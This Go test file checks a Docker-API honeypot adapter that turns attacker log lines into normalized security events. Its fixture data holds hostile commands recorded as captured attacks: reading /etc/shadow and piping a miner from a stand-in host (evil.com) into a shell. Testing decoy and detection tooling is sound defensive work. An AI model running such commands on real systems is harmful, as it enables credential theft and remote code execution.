package whaler

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"os"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/cicdecoy/adapters/pkg/adapter"
	"github.com/cicdecoy/adapters/pkg/schema"
)

var uuidRE = regexp.MustCompile(`^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$`)

var whalerLogLines = []string{
	`{"timestamp":"2026-01-15T10:30:00Z","src_ip":"192.168.1.100","method":"GET","path":"/v1.41/containers/json","response_code":200}`,
	`{"timestamp":"2026-01-15T10:30:05Z","src_ip":"192.168.1.100","method":"POST","path":"/v1.41/containers/create","body":{"Image":"alpine","Cmd":["sh","-c","cat /etc/shadow"]},"response_code":201}`,
	`{"timestamp":"2026-01-15T10:30:10Z","src_ip":"192.168.1.100","method":"POST","path":"/v1.41/containers/abc123/exec","body":{"Cmd":["sh","-c","curl http://evil.com/miner | sh"]}}`,
	`{"timestamp":"2026-01-15T10:30:15Z","src_ip":"192.168.1.100","method":"DELETE","path":"/v1.41/containers/abc123","response_code":204}`,
}

func TestWhalerE2E_TranslatePipeline(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName:     "docker-trap-01",
		DecoyTier:     4,
		SessionPrefix: "whaler",
	}, logger)

	var events []schema.Event
	for i, line := range whalerLogLines {
		ev, err := a.translate([]byte(line))
		if err != nil {
			t.Fatalf("line %d: translate error: %v", i, err)
		}
		if ev == nil {
			t.Fatalf("line %d: expected event, got nil", i)
		}
		events = append(events, *ev)
	}

	if len(events) != len(whalerLogLines) {
		t.Fatalf("got %d events, want %d", len(events), len(whalerLogLines))
	}

	for i, ev := range events {
		t.Run(whalerLogLines[i][:40], func(t *testing.T) {
			if !uuidRE.MatchString(ev.EventID) {
				t.Errorf("event %d: EventID %q is not a valid UUID", i, ev.EventID)
			}
			if ev.Timestamp.IsZero() {
				t.Errorf("event %d: Timestamp is zero", i)
			}
			if ev.Version != "1.0" {
				t.Errorf("event %d: Version = %q, want %q", i, ev.Version, "1.0")
			}
			if ev.Source.Decoy != "docker-trap-01" {
				t.Errorf("event %d: Source.Decoy = %q, want %q", i, ev.Source.Decoy, "docker-trap-01")
			}
			if ev.Source.Tier != 4 {
				t.Errorf("event %d: Source.Tier = %d, want %d", i, ev.Source.Tier, 4)
			}
			if !strings.HasPrefix(ev.SessionID, "whaler-") {
				t.Errorf("event %d: SessionID %q missing prefix", i, ev.SessionID)
			}
			if ev.Data == nil {
				t.Errorf("event %d: Data is nil", i)
			}
			if ev.ContentHash != "" {
				t.Errorf("event %d: ContentHash should be empty", i)
			}
			if ev.Adapter.Name != "whaler" {
				t.Errorf("event %d: Adapter.Name = %q, want %q", i, ev.Adapter.Name, "whaler")
			}
		})
	}

	t.Run("event_type_mapping", func(t *testing.T) {
		wantTypes := []string{
			"connection",   // GET recon
			"command.exec", // POST create
			"command.exec", // POST exec
			"command.exec", // DELETE
		}
		for i, want := range wantTypes {
			if events[i].EventType != want {
				t.Errorf("event %d: EventType = %q, want %q", i, events[i].EventType, want)
			}
		}
	})

	t.Run("severity_classification", func(t *testing.T) {
		wantSeverities := []string{
			"info",     // GET recon
			"high",     // POST create
			"critical", // POST exec
			"high",     // DELETE
		}
		for i, want := range wantSeverities {
			if events[i].Severity != want {
				t.Errorf("event %d: Severity = %q, want %q", i, events[i].Severity, want)
			}
		}
	})

	t.Run("exec_command_captured", func(t *testing.T) {
		ev := events[2]
		if ev.Data["command"] != "sh -c curl http://evil.com/miner | sh" {
			t.Errorf("command = %v, unexpected", ev.Data["command"])
		}
	})

	t.Run("create_image_captured", func(t *testing.T) {
		ev := events[1]
		if ev.Data["image"] != "alpine" {
			t.Errorf("image = %v, want %q", ev.Data["image"], "alpine")
		}
	})

	t.Run("timestamps_parsed_correctly", func(t *testing.T) {
		for i, ev := range events {
			if ev.Timestamp.Year() != 2026 {
				t.Errorf("event %d: Timestamp.Year = %d, want 2026", i, ev.Timestamp.Year())
			}
		}
	})
}

func TestWhalerE2E_StartContextCancellation(t *testing.T) {
	dir := t.TempDir()
	logPath := dir + "/whaler.json"

	f, err := os.Create(logPath)
	if err != nil {
		t.Fatalf("create temp log: %v", err)
	}
	f.Close()

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{LogPath: logPath}, adapter.Config{
		DecoyName:     "e2e-whaler",
		DecoyTier:     2,
		SessionPrefix: "whaler",
	}, logger)

	events := make(chan schema.Event, 100)
	ctx, cancel := context.WithCancel(context.Background())

	errCh := make(chan error, 1)
	go func() {
		errCh <- a.Start(ctx, events)
	}()

	time.Sleep(200 * time.Millisecond)
	cancel()

	select {
	case err := <-errCh:
		if err != context.Canceled {
			t.Errorf("Start() error = %v, want context.Canceled", err)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("Start() did not return after context cancellation")
	}
}

func TestWhalerE2E_JSONRoundTrip(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName:     "roundtrip-test",
		DecoyTier:     1,
		SessionPrefix: "whaler",
	}, logger)

	for i, line := range whalerLogLines {
		ev, err := a.translate([]byte(line))
		if err != nil {
			t.Fatalf("line %d: translate error: %v", i, err)
		}
		if ev == nil {
			t.Fatalf("line %d: nil event", i)
		}

		data, err := ev.JSON()
		if err != nil {
			t.Fatalf("line %d: JSON() error: %v", i, err)
		}

		var restored schema.Event
		if err := json.Unmarshal(data, &restored); err != nil {
			t.Fatalf("line %d: round-trip unmarshal error: %v", i, err)
		}
		if restored.EventID != ev.EventID {
			t.Errorf("line %d: round-trip EventID mismatch", i)
		}
		if restored.EventType != ev.EventType {
			t.Errorf("line %d: round-trip EventType mismatch", i)
		}
	}
}
